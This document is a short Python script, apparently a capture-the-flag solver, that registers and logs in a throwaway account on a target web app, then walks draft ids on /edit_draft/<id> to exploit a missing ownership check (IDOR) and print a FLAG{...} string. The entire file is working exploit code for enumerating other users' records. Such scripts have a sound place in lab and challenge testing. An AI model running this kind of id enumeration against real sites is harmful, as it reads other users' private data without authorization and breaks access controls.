import sys, re, html, uuid, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
def call(p, data=None):
    if data is not None: data = urllib.parse.urlencode(data).encode()
    return op.open(base + p, data).read().decode(errors='replace')
user, pw = 'u' + uuid.uuid4().hex[:10], 'Pw' + uuid.uuid4().hex[:10]
call('/register', {'username': user, 'password': pw, 'confirm_password': pw})
assert user in call('/login', {'username': user, 'password': pw})
# IDOR: /edit_draft/<id> has no ownership check; walk draft ids
for did in range(1, 30):
    try: body = call('/edit_draft/%d' % did)
    except urllib.error.HTTPError: continue
    m = re.search(r'FLAG\{[^}]+\}', html.unescape(body))
    if m: print(m.group(0)); sys.exit(0)
sys.exit(1)
